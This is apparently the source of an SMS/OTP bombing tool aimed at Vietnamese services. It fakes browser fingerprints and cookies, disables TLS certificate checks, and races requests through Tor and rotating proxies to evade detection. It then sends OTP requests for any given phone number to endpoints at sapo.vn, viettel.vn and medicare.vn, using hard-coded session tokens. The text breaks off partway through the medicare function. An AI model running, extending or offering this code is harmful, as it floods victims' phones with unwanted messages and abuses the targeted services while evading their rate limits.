import sys
import re
import ssl
import asyncio
import aiohttp
from aiohttp import ClientSession, ClientTimeout, TCPConnector
from aiohttp_socks import ProxyConnector
import random
import time
import functools
import string
import uuid
import hashlib
from fake_useragent import UserAgent
from typing import List, Dict, Optional, Tuple
import json

class AnonymityManager:
    def __init__(self):
        self.user_agents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 11.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 13_6_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:121.0) Gecko/20100101 Firefox/121.0',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0',
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36 Edg/121.0.0.0',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15',
        ]
        self.accept_languages = [
            'vi,vi-VN;q=0.9,en-US;q=0.8,en;q=0.7',
            'vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7,fr;q=0.6',
            'vi,vi-VN;q=0.9,fr-FR;q=0.8,fr;q=0.7,en-US;q=0.6,en;q=0.5',
            'vi-VN,vi;q=0.9,en;q=0.8,fr;q=0.7,zh-CN;q=0.6',
            'en-US,en;q=0.9,vi;q=0.8,vi-VN;q=0.7',
            'en-US,en;q=0.9,vi-VN;q=0.8,vi;q=0.7,zh;q=0.6',
        ]
        self.platforms = [
            ('Windows', 'Win32', '"Windows"'),
            ('Windows', 'Win32', '"Windows"'),
            ('macOS', 'MacIntel', '"macOS"'),
            ('Linux', 'Linux x86_64', '"Linux"'),
        ]
        self.screen_resolutions = [
            (1920, 1080), (1366, 768), (1536, 864), (1440, 900),
            (1920, 1200), (2560, 1440), (1680, 1050), (1280, 720)
        ]

    def generate_realistic_cookies(self):
        now_timestamp = int(time.time())
        random_id = str(uuid.uuid4())
        session_id = hashlib.md5(f"{random_id}{now_timestamp}".encode()).hexdigest()

        fbp = f"fb.1.{now_timestamp - random.randint(86400, 604800)}.{random.randint(100000000000000000, 999999999999999999)}"
        ga_id = f"GA1.2.{random.randint(1000000000, 9999999999)}.{now_timestamp - random.randint(86400, 2592000)}"
        gid = f"GA1.2.{random.randint(100000000, 999999999)}.{now_timestamp - random.randint(0, 86400)}"

        cookies = {
            '_fbp': fbp,
            '_gcl_au': f'1.1.{random.randint(100000000, 999999999)}.{now_timestamp - random.randint(1, 86400)}',
            'mousestats_vi': ''.join(random.choices('abcdef0123456789', k=20)),
            '_tt_enable_cookie': '1',
            '_ttp': ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789', k=27)),
            '_ym_uid': f'{now_timestamp}{random.randint(100000000, 999999999)}',
            '_ym_d': str(now_timestamp - random.randint(0, 86400)),
            '_gid': gid,
            '_clck': f'{random.randint(10000, 99999)}%7C2%7C{random.choice(["fnc", "fnd", "fne"])}%7C0%7C{random.randint(1000, 9999)}',
            '_ym_isad': str(random.randint(1, 2)),
            '__cfruid': hashlib.sha1(f'{session_id}{now_timestamp}'.encode()).hexdigest()[:32] + f'-{now_timestamp}',
            '_ym_visorc': random.choice(['w', 'b']),
            '_ga': ga_id,
            'ec_png_utm': str(uuid.uuid4()),
            'ec_png_client': 'false',
            'ec_png_client_utm': 'null',
            'ec_cache_utm': str(uuid.uuid4()),
            'ec_cache_client': 'false', 
            'ec_cache_client_utm': 'null',
            'ec_etag_client': 'false',
            'ec_etag_utm': str(uuid.uuid4()),
            'ec_etag_client_utm': 'null',
            '_clsk': f'{random.choice(["1kt5hyl", "2mn8kpq", "3po9lrx"])}%7C{now_timestamp * 1000}%7C{random.randint(1, 5)}%7C1%7Cx.clarity.ms%2Fcollect',
            '_ga_EBK41LH7H5': f'GS1.1.{now_timestamp - random.randint(1, 86400)}.{random.randint(1, 10)}.{random.randint(0, 1)}.{now_timestamp}.{random.randint(1, 99)}.0.0',
            'uid': str(uuid.uuid4()),
            'client': 'false',
            'client_utm': 'null',
        }

        xsrf_token = self._generate_laravel_token()
        session_token = self._generate_laravel_token()
        utm_token = self._generate_laravel_token()

        cookies.update({
            'XSRF-TOKEN': xsrf_token,
            'sessionid': session_token,
            'utm_uid': utm_token
        })

        return cookies

    def _generate_laravel_token(self):
        iv_part = ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=', k=24))
        value_part = ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/=', k=180))
        mac_part = ''.join(random.choices('abcdef0123456789', k=64))

        token_data = {
            'iv': iv_part,
            'value': value_part,
            'mac': mac_part,
            'tag': ''
        }
        import urllib.parse
        token_json = json.dumps(token_data, separators=(',', ':'))
        return urllib.parse.quote(token_json, safe='')
    def get_random_headers(self):
        return self.generate_realistic_headers()

    def generate_realistic_headers(self, target_url='https://vietloan.vn'):
        user_agent = random.choice(self.user_agents)
        accept_language = random.choice(self.accept_languages)
        platform_name, platform_detail, sec_platform = random.choice(self.platforms)
        chrome_version = "126"  # Default
        if "Chrome/" in user_agent:
            try:
                chrome_part = user_agent.split("Chrome/")[1].split()[0].split(".")[0]
                chrome_version = chrome_part
            except:
                chrome_version = str(random.randint(120, 126))

        if "Chrome" in user_agent and "Edg" not in user_agent:
            sec_ch_ua = f'"Not/A)Brand";v="8", "Chromium";v="{chrome_version}", "Google Chrome";v="{chrome_version}"'
        elif "Edg" in user_agent:
            sec_ch_ua = f'"Not/A)Brand";v="8", "Chromium";v="{chrome_version}", "Microsoft Edge";v="{chrome_version}"'
        elif "Firefox" in user_agent:
            sec_ch_ua = '"Firefox";v="121"'
        else:
            sec_ch_ua = f'"Not/A)Brand";v="8", "Chromium";v="{chrome_version}"'

        headers = {
            'accept': random.choice([
                '*/*',
                'application/json, text/plain, */*',
                'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8'
            ]),
            'accept-language': accept_language,
            'cache-control': random.choice([
                'no-cache',
                'no-store',
                'max-age=0',
                'no-cache, no-store, must-revalidate'
            ]),
            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'origin': 'https://vietloan.vn',
            'pragma': 'no-cache',
            'priority': random.choice(['u=1, i', 'u=0, i', 'u=2, i']),
            'referer': 'https://vietloan.vn/register',
            'sec-ch-ua': sec_ch_ua,
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': sec_platform,
            'sec-fetch-dest': random.choice(['empty', 'document', 'script']),
            'sec-fetch-mode': random.choice(['cors', 'navigate', 'same-origin']),
            'sec-fetch-site': 'same-origin',
            'user-agent': user_agent,
            'x-requested-with': 'XMLHttpRequest',
        }

        optional_headers = {
            'dnt': random.choice(['1', '0']),
            'upgrade-insecure-requests': '1',
            'accept-encoding': random.choice([
                'gzip, deflate, br',
                'gzip, deflate',
                'gzip, deflate, br, zstd'
            ]),
            'connection': random.choice(['keep-alive', 'close']),
        }

        for key, value in optional_headers.items():
            if random.random() > 0.3:
                headers[key] = value

        return headers

    def generate_csrf_token(self):
        return ''.join(random.choices('ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789', k=40))

anonymity_manager = AnonymityManager()

ssl_context = ssl.create_default_context()
ssl_context.check_hostname = False
ssl_context.verify_mode = ssl.CERT_NONE
ssl_context.set_ciphers('ECDHE+AESGCM:ECDHE+CHACHA20:DHE+AESGCM:DHE+CHACHA20:!aNULL:!MD5:!DSS')
ssl_context.minimum_version = ssl.TLSVersion.TLSv1_2

class ProxyManager:
    def __init__(self, proxy_file='proxies.txt'):
        self.proxy_file = proxy_file
        self.http_proxies = []
        self.working_proxies = []
        self.dead_proxies = set()
        self.last_check_time = 0
        self.check_interval = 120  # 2 phút cache

    async def load_proxies(self):
        try:
            with open(self.proxy_file, 'r') as f:
                proxies = []
                for line in f:
                    line = line.strip()
                    if line and not line.startswith('#'):
                        if '@' in line:
                            auth, addr = line.split('@')
                            proxy_url = f'http://{auth}@{addr}'
                        else:
                            proxy_url = f'http://{line}'
                        proxies.append(proxy_url)
                self.http_proxies = proxies

        except FileNotFoundError:
            print(f"❌ Không tìm thấy file {self.proxy_file}")
            self.http_proxies = []

    async def check_proxy(self, proxy_url: str) -> bool:
        try:
            connector = TCPConnector(ssl=ssl_context, limit=1, enable_cleanup_closed=True)
            timeout = ClientTimeout(total=3)
            headers = anonymity_manager.get_random_headers()

            async with ClientSession(connector=connector, timeout=timeout) as session:
                async with session.get('https://httpbin.org/ip', 
                                     proxy=proxy_url,
                                     headers=headers) as response:
                    if response.status == 200:
                        return True
        except:
            pass
        return False

    async def get_single_proxy(self) -> Optional[str]:  # FIX: Proper type hint
        if not self.http_proxies:
            await self.load_proxies()

        if not self.http_proxies:
            return None

        current_time = time.time()
        if (self.working_proxies and 
            current_time - self.last_check_time <= self.check_interval):
            return random.choice(self.working_proxies)

        available_proxies = [p for p in self.http_proxies if p not in self.dead_proxies]
        if not available_proxies:
            self.dead_proxies.clear()
            available_proxies = self.http_proxies.copy()

        test_count = min(2, len(available_proxies))
        test_proxies = random.sample(available_proxies, test_count)

        try:
            tasks = [self.check_proxy(proxy) for proxy in test_proxies]
            results = await asyncio.wait_for(asyncio.gather(*tasks, return_exceptions=True), timeout=4)

            for proxy, result in zip(test_proxies, results):
                if result is True:
                    if proxy not in self.working_proxies:
                        self.working_proxies.append(proxy)
                        self.last_check_time = current_time
                    return proxy
                else:
                    self.dead_proxies.add(proxy)

        except:
            for proxy in test_proxies:
                self.dead_proxies.add(proxy)

        return None

    async def create_proxy_session(self, proxy_url: str) -> ClientSession:
        connector = TCPConnector(ssl=ssl_context, limit=10, enable_cleanup_closed=True)
        timeout = ClientTimeout(total=10)
        return ClientSession(connector=connector, timeout=timeout, trust_env=True)

proxy_manager = ProxyManager()

class EnhancedSession:
    @staticmethod
    async def create_session_with_retry(proxies=None):
        timeout = ClientTimeout(total=15, connect=6)

        if proxies and 'http' in proxies:
            proxy_url = proxies['http']
            if 'socks5://' in proxy_url:
                proxy_url = proxy_url.replace('socks5://', '')
                connector = ProxyConnector.from_url(f'socks5://{proxy_url}')
            else:
                connector = TCPConnector(
                    ssl=ssl_context, 
                    limit=30,
                    limit_per_host=15,
                    keepalive_timeout=20,
                    enable_cleanup_closed=True
                )
        else:
            connector = TCPConnector(
                ssl=ssl_context, 
                limit=30,
                limit_per_host=15,
                keepalive_timeout=20,
                enable_cleanup_closed=True
            )

        headers = anonymity_manager.get_random_headers()

        session = ClientSession(
            connector=connector,
            timeout=timeout,
            trust_env=True,
            headers=headers
        )

        return session

class TorManager:
    def __init__(self):
        self.tor_configs = [
            {'proxy_port': 9050},
            {'proxy_port': 9051},
            {'proxy_port': 9052},
            {'proxy_port': 10050},
            {'proxy_port': 9053},
            {'proxy_port': 10052},
            {'proxy_port': 10053},
            {'proxy_port': 10051}        
        ]
        self.current_sessions = {
            'direct': None, 
            'tor': None, 
            'http_proxies': []  # List of active proxy sessions
        }

    async def get_sessions(self, iteration):
        await self._close_old_sessions()            
        await asyncio.sleep(random.uniform(0.3, 1.0))
        direct_session = await EnhancedSession.create_session_with_retry()
        config = random.choice(self.tor_configs)
        tor_proxies = {
            'http': f'socks5://127.0.0.1:{config["proxy_port"]}',
            'https': f'socks5://127.0.0.1:{config["proxy_port"]}'
        }
        tor_session = await EnhancedSession.create_session_with_retry(tor_proxies)
        http_proxy_sessions = []
        for i in range(2):  # Tạo 2 proxy sessions
            proxy_url = await proxy_manager.get_single_proxy()
            if proxy_url:
                proxy_session = await proxy_manager.create_proxy_session(proxy_url)
                http_proxy_sessions.append({
                    'session': proxy_session,
                    'proxy_url': proxy_url,
                    'index': i
                })

        print(f"[LẦN {iteration}] Sessions: Direct + Tor:{config['proxy_port']} + HTTP:{len(http_proxy_sessions)} proxies")

        self.current_sessions = {
            'direct': direct_session,
            'tor': tor_session,
            'http_proxies': http_proxy_sessions
        }

        return direct_session, tor_session, http_proxy_sessions

    async def _close_old_sessions(self):
        close_tasks = []

        if self.current_sessions['direct']:
            close_tasks.append(self._safe_close_session(self.current_sessions['direct']))
        if self.current_sessions['tor']:
            close_tasks.append(self._safe_close_session(self.current_sessions['tor']))
        for proxy_info in self.current_sessions['http_proxies']:
            if isinstance(proxy_info, dict) and 'session' in proxy_info:
                close_tasks.append(self._safe_close_session(proxy_info['session']))

        if close_tasks:
            await asyncio.gather(*close_tasks, return_exceptions=True)

    async def _safe_close_session(self, session):
        try:
            if not session.closed:
                await session.close()
        except Exception:
            pass

    async def close_sessions(self):
        await self._close_old_sessions()
        self.current_sessions = {'direct': None, 'tor': None, 'http_proxies': []}

tor_manager = TorManager()

async def multi_request_race(method, url, session_direct, session_tor, http_proxy_sessions, **kwargs):
    async def make_request_safe(session, conn_type, proxy_url=None):
        for attempt in range(2):  # Chỉ retry 1 lần
            try:
                start_time = time.time()
                local_kwargs = kwargs.copy()

                base_headers = anonymity_manager.get_random_headers()
                custom_headers = local_kwargs.get('headers', {})
                headers = {**base_headers, **custom_headers}

                headers.update({
                    'sec-ch-ua': f'"Chromium";v="{random.randint(110,130)}", "Not)A;Brand";v="99"',
                    'sec-ch-ua-mobile': '?0',
                    'sec-ch-ua-platform': f'"{random.choice(["Windows", "macOS", "Linux"])}"',
                })

                timeout_val = 8 + (attempt * 2)
                timeout = ClientTimeout(total=timeout_val, connect=4)

                if attempt > 0:
                    await asyncio.sleep(random.uniform(0.5, 1.5))
                else:
                    await asyncio.sleep(random.uniform(0.1, 0.5))

                request_params = {
                    'headers': headers,
                    'timeout': timeout,
                    'ssl': ssl_context
                }

                if proxy_url:
                    request_params['proxy'] = proxy_url

                if 'json' in local_kwargs:
                    request_params['json'] = local_kwargs['json']
                if 'data' in local_kwargs:
                    request_params['data'] = local_kwargs['data']
                if 'cookies' in local_kwargs:
                    request_params['cookies'] = local_kwargs['cookies']
                if 'params' in local_kwargs:
                    request_params['params'] = local_kwargs['params']

                async with session.request(method, url, **request_params) as response:
                    elapsed = time.time() - start_time
                    content = await response.text()

                    if response.status in [200, 201, 202, 302]:
                        return {
                            'success': True,
                            'status': response.status,
                            'content': content,
                            'connection': conn_type,
                            'elapsed': elapsed,
                            'attempt': attempt + 1
                        }
                    elif attempt == 1:  # Last attempt
                        return {
                            'success': False,
                            'status': response.status,
                            'content': content,
                            'connection': conn_type,
                            'error': f"Status {response.status}",
                            'elapsed': elapsed
                        }
            except asyncio.CancelledError:
                raise  # Re-raise CancelledError
            except Exception as e:
                if attempt == 1:  # Last attempt
                    return {
                        'success': False,
                        'connection': conn_type,
                        'error': str(e)[:50],
                        'elapsed': time.time() - start_time if 'start_time' in locals() else 0
                    }

        return {'success': False, 'connection': conn_type, 'error': "All attempts failed"}

    tasks = []
    temp_sessions = []  # FIX: Không cần temp sessions nữa vì đã quản lý trong TorManager
    tasks.append(asyncio.create_task(make_request_safe(session_direct, "direct")))
    tasks.append(asyncio.create_task(make_request_safe(session_tor, "tor")))
    for proxy_info in http_proxy_sessions:
        if isinstance(proxy_info, dict):
            session = proxy_info['session']
            proxy_url = proxy_info['proxy_url']
            conn_type = f"http_proxy_{proxy_info['index']}"
            tasks.append(asyncio.create_task(make_request_safe(session, conn_type, proxy_url)))

    try:
        timeout_duration = random.uniform(10, 15)
        done, pending = await asyncio.wait(tasks, return_when=asyncio.FIRST_COMPLETED, timeout=timeout_duration)

        success_result = None
        for task in done:
            if not task.cancelled():
                try:
                    result = await task
                    if result.get('success'):
                        success_result = result
                        break
                except Exception:
                    continue

        for task in pending:
            if not task.done():
                task.cancel()

        if pending:
            await asyncio.gather(*pending, return_exceptions=True)

        if success_result:
            return success_result

        if done:
            for task in done:
                if not task.cancelled():
                    try:
                        return await task
                    except Exception:
                        continue

        return {'success': False, 'error': 'All requests failed or timed out', 'connection': 'none'}

    except asyncio.TimeoutError:
        for task in tasks:
            if not task.done():
                task.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)
        return {'success': False, 'error': 'Request timeout', 'connection': 'timeout'}

    except Exception as e:
        for task in tasks:
            if not task.done():
                task.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)
        return {'success': False, 'error': str(e), 'connection': 'exception'}

    finally:
        # FIX: Không cần đóng temp sessions vì đã được quản lý trong TorManager
        pass

async def make_request(method, url, **kwargs):
    direct_session = tor_manager.current_sessions['direct']
    tor_session = tor_manager.current_sessions['tor'] 
    http_proxy_sessions = tor_manager.current_sessions['http_proxies']

    if not direct_session or not tor_session:
        raise Exception("Sessions not initialized")

    return await multi_request_race(method, url, direct_session, tor_session, http_proxy_sessions, **kwargs)

async def check_current_ips():
    direct_session = tor_manager.current_sessions['direct']
    tor_session = tor_manager.current_sessions['tor']
    http_proxy_sessions = tor_manager.current_sessions['http_proxies']

    async def get_ip(session, conn_type, proxy_url=None):
        try:
            timeout = aiohttp.ClientTimeout(total=6)
            request_params = {'timeout': timeout}
            if proxy_url:
                request_params['proxy'] = proxy_url

            async with session.get('https://httpbin.org/ip', **request_params) as response:
                if response.status == 200:
                    ip_info = await response.json()
                    return f"{conn_type}: {ip_info['origin']}"
                else:
                    return f"{conn_type}: Status {response.status}"
        except Exception as e:
            return f"{conn_type}: Error - {str(e)[:50]}"

    tasks = [
        get_ip(direct_session, "Direct"),
        get_ip(tor_session, "Tor")
    ]
    for proxy_info in http_proxy_sessions:
        if isinstance(proxy_info, dict):
            session = proxy_info['session']
            proxy_url = proxy_info['proxy_url']
            conn_type = f"HTTP_Proxy_{proxy_info['index']}"
            tasks.append(get_ip(session, conn_type, proxy_url))

    results = await asyncio.gather(*tasks, return_exceptions=True)

    for result in results:
        if not isinstance(result, Exception):
            print(f"  → {result}")

async def initialize_sessions(iteration=1):
    return await tor_manager.get_sessions(iteration)

async def cleanup_sessions():
    await tor_manager.close_sessions()

async def get(url, **kwargs):
    return await make_request('GET', url, **kwargs)

async def post(url, **kwargs):
    return await make_request('POST', url, **kwargs)

async def put(url, **kwargs):
    return await make_request('PUT', url, **kwargs)

async def delete(url, **kwargs):
    return await make_request('DELETE', url, **kwargs)

# ===========================================
# UTILITY FUNCTIONS - String Generation
# ===========================================

def generate_random_string(length, charset=None):
    """Tạo chuỗi ngẫu nhiên với độ dài và bộ ký tự tùy chỉnh"""
    if charset is None:
        charset = string.ascii_letters + string.digits
    return ''.join(random.choices(charset, k=length))

def generate_digits_only(length):
    """Tạo chuỗi chỉ chứa số"""
    return ''.join(random.choices(string.digits, k=length))

def generate_hex_string(length):
    """Tạo chuỗi hex (0-9, a-f)"""
    return ''.join(random.choices('0123456789abcdef', k=length))

def generate_device_imei():
    """Tạo Device IMEI theo format UUID"""
    return (
        generate_random_string(8) + '-' +
        generate_random_string(4) + '-' +
        generate_random_string(4) + '-' +
        generate_random_string(4) + '-' +
        generate_random_string(12)
    )

def generate_secure_token():
    """Tạo token bảo mật phức tạp"""
    return (
        generate_random_string(22) + ':' +
        generate_random_string(9) + '-' +
        generate_random_string(20) + '-' +
        generate_random_string(12) + '-' +
        generate_random_string(7) + '-' +
        generate_random_string(7) + '-' +
        generate_random_string(53) + '-' +
        generate_random_string(9) + '_' +
        generate_random_string(11) + '-' +
        generate_random_string(4)
    )

def generate_random_email(domain='gmail.com'):
    length = random.randint(5, 10)
    email_name = generate_random_string(length, string.ascii_lowercase + string.digits)
    return f'{email_name}@{domain}'

def generate_vietnamese_name():
    """Tạo tên người Việt Nam ngẫu nhiên"""
    first_names = ["Nguyễn", "Trần", "Lê", "Phạm", "Hoàng", "Huỳnh", "Phan", "Vũ", "Võ", "Đặng"]
    last_names = ["Minh", "Hương", "Linh", "Anh", "Phong", "Lan", "Nam", "Hoa", "Tuấn", "Mai"]
    return f"{random.choice(first_names)} {random.choice(last_names)}"

def convert_phone(phone):
    if phone.startswith('0'):
        return '+84' + phone[1:]
    return phone

def generate_device_id(format_type='v1'):
    if format_type == 'v1':
        def random_segment(length):
            return generate_random_string(length, string.ascii_uppercase + string.digits)
        return f"{random_segment(2)}7D7{random_segment(1)}6{random_segment(1)}E-D52E-46EA-8861-ED{random_segment(1)}BB{random_segment(2)}86{random_segment(3)}"
    else:
        return generate_random_string(32, string.ascii_uppercase + string.digits)

def format_uuid_style(device_id):
    if len(device_id) >= 32:
        return f"{device_id[:8]}-{device_id[8:12]}-{device_id[12:16]}-{device_id[16:20]}-{device_id[20:32]}"
    return device_id

def get_sample_email():
    return generate_random_email()

def get_sample_tracking_id():
    return (
        generate_random_string(53) + '-' + generate_random_string(86) + '-' + generate_random_string(121) +
        '_' + generate_random_string(2) + '-' + generate_random_string(94) + '-' + generate_random_string(3) +
        '_' + generate_random_string(9) + '-' + generate_random_string(15) + '_' + generate_random_string(17) +
        '-' + generate_random_string(39) + '_' + generate_random_string(85) + '_' + generate_random_string(34)
    )

async def ok_sapo(phone):
    cookies = {
        'landing_page': 'https://www.sapo.vn/',
        'start_time': '07/30/2024 16:21:32',
        'lang': 'vi',
        'G_ENABLED_IDPS': 'google',
        'source': 'https://www.sapo.vn/dang-nhap-kenh-ban-hang.html',
        'referral': 'https://accounts.sapo.vn/',
        'pageview': '7',
    }

    headers = {
        'accept': '*/*',
        'accept-language': 'vi,en-US;q=0.9,en;q=0.8',
        'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
        'dnt': '1',
        'origin': 'https://www.sapo.vn',
        'priority': 'u=1, i',
        'referer': 'https://www.sapo.vn/dang-nhap-kenh-ban-hang.html',
        'sec-ch-ua': '"Not)A;Brand";v="99", "Microsoft Edge";v="127", "Chromium";v="127"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36 Edg/127.0.0.0',
    }

    data = {
        'phonenumber': phone,
    }

    return await make_request('POST', 'https://www.sapo.vn/fnb/sendotp', cookies=cookies, headers=headers, data=data, timeout=6)

async def ok_viettel(phone):
    cookies = {
        'laravel_session': 'ubn0cujNbmoBY3ojVB6jK1OrX0oxZIvvkqXuFnEf',
        'redirectLogin': 'https://viettel.vn/myviettel',
        'XSRF-TOKEN': 'eyJpdiI6ImxkRklPY1FUVUJvZlZQQ01oZ1MzR2c9PSIsInZhbHVlIjoiWUhoVXVBWUhkYmJBY0JieVZEOXRPNHorQ2NZZURKdnJiVDRmQVF2SE9nSEQ0a0ZuVGUwWEVDNXp0K0tiMWRlQyIsIm1hYyI6ImQ1NzFjNzU3ZGM3ZDNiNGMwY2NmODE3NGFkN2QxYzI0YTRhMTIxODAzZmM3YzYwMDllYzNjMTc1M2Q1MGMwM2EifQ%3D%3D',
    }

    headers = {
        'Accept': 'application/json, text/plain, */*',
        'Accept-Language': 'vi,en-US;q=0.9,en;q=0.8',
        'Connection': 'keep-alive',
        'Content-Type': 'application/json;charset=UTF-8',
        'DNT': '1',
        'Origin': 'https://viettel.vn',
        'Referer': 'https://viettel.vn/myviettel',
        'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36 Edg/127.0.0.0',
        'X-CSRF-TOKEN': 'H32gw4ZAkTzoN8PdQkH3yJnn2wvupVCPCGx4OC4K',
        'X-Requested-With': 'XMLHttpRequest',
        'X-XSRF-TOKEN': 'eyJpdiI6ImxkRklPY1FUVUJvZlZQQ01oZ1MzR2c9PSIsInZhbHVlIjoiWUhoVXVBWUhkYmJBY0JieVZEOXRPNHorQ2NZZURKdnJiVDRmQVF2SE9nSEQ0a0ZuVGUwWEVDNXp0K0tiMWRlQyIsIm1hYyI6ImQ1NzFjNzU3ZGM3ZDNiNGMwY2NmODE3NGFkN2QxYzI0YTRhMTIxODAzZmM3YzYwMDllYzNjMTc1M2Q1MGMwM2EifQ==',
        'sec-ch-ua': '"Not)A;Brand";v="99", "Microsoft Edge";v="127", "Chromium";v="127"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
    }

    json_data = {
        'phone': phone,
        'typeCode': 'DI_DONG',
        'actionCode': 'myviettel://login_mobile',
        'type': 'otp_login',
    }

    return await make_request('POST', 'https://viettel.vn/api/getOTPLoginCommon', cookies=cookies, headers=headers, json=json_data, timeout=6)

async def ok_medicare(phone):
    cookies = {
        'SERVER': 'nginx2',
        '_gcl_au': '1.1.481698065.1722327865',
        '_tt_enable_cookie': '1',
        '_ttp': 'sCpx7m_MUB9D7tZklNI1kEjX_05',
        '_gid': 'GA1.2.1931976026.1722327868',
        '_ga_CEMYNHNKQ2': 'GS1.1.1722327866.1.1.1722327876.0.0.0',
        '_ga_8DLTVS911W': 'GS1.1.1722327866.1.1.1722327876.0.0.0',
        '_ga_R7XKMTVGEW': 'GS1.1.1722327866.1.1.1722327876.50.0.0',
        '_ga': 'GA1.2.535777579.1722327867',
        'XSRF-TOKEN': 'eyJpdiI6ImFZV0RqYTlINlhlL0FrUEdIaEdsSVE9PSIsInZhbHVlIjoiZkEvVFhpb0VYbC85RTJtNklaWXJONE1oSEFzM2JMdjdvRlBseENjN3VKRzlmelRaVFFHc2JDTE42UkxCRnhTd3Z5RHJmYVZvblVBZCs1dDRvSk5lemVtRUlYM1Uzd1RqV0YydEpVaWJjb2oyWlpvekhDRHBVREZQUVF0cTdhenkiLCJtYWMiOiIyZjUwNDcyMmQzODEwNjUzOTg3YmJhY2ZhZTY2YmM2ODJhNzUwOTE0YzdlOWU5MmYzNWViM2Y0MzNlODM5Y2MzIiwidGFnIjoiIn0%3D',
        'medicare_session': 'eyJpdiI6InRFQ2djczdiTDRwTHhxak8wcTZnZVE9PSIsInZhbHVlIjoiZW8vM0ZRVytldlR1Y0M1SFZYYlVvN3NrN0x6UmFXQysyZW5FbTI2WnBCUXV1RE5qbCtPQ1I0YUJnSzR4M1FUYkRWaDUvZVZVRkZ4eEU4TWlGL2JNa3NmKzE1bFRiaHkzUlB0TXN0UkN6SW5ZSjF2dG9sODZJUkZyL3FnRkk1NE8iLCJtYWMiOiJmZGIyNTNkMjcyNGUxNGY0ZjQwZjBiY2JjYmZhMGE1Y2Q1NTBlYjI3OWM2MTQ0YTViNDU0NjA5YThmNDQyMzYwIiwidGFnIjoiIn0%3D',
    }

    headers = {
        'Accept': 'application/json, text/plain, */*',
        'Accept-Language': 'vi,fr-FR;q=0.9,fr;q=0.8,en-US;q=0.7,en;q=0.6',
        'Connection': 'keep-alive',
        'Content-Type': 'application/json',
        'Origin': 'https://medicare.vn',
        'Referer': 'https://medicare.vn/login',
        'Sec-Fetch-Dest': 'empty',
        'Sec-Fetch-Mode': 'cors',
        'Sec-Fetch-Site': 'same-origin',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36',
        'X-XSRF-TOKEN': 'eyJpdiI6ImFZV0RqYTlINlhlL0FrUEdIaEdsSVE9PSIsInZhbHVlIjoiZkEvVFhpb0VYbC85RTJtNklaWXJONE1oSEFzM2JMdjdvRlBseENjN3VKRzlmelRaVFFHc2JDTE42UkxCRnhTd3Z5RHJmYVZvblVBZCs1dDRvSk5lemVtRUlYM1Uzd1RqV0YydEpVaWJjb2oyWlpvekhDRHBVREZQUVF0cTdhenkiLCJtYWMiOiIyZjUwNDcyMmQzODEwNjUzOTg3YmJhY2ZhZTY2YmM2ODJhNzUwOTE0YzdlOWU5MmYzNWViM2Y0MzNlODM5Y2MzIiwidGFnIjoiIn0=',
        'sec-ch-ua': '"Google Chrome";v="125", "Chromium";v="125", "Not.A/Brand";v="24"',
        'sec-ch-ua-mobile': '?0',
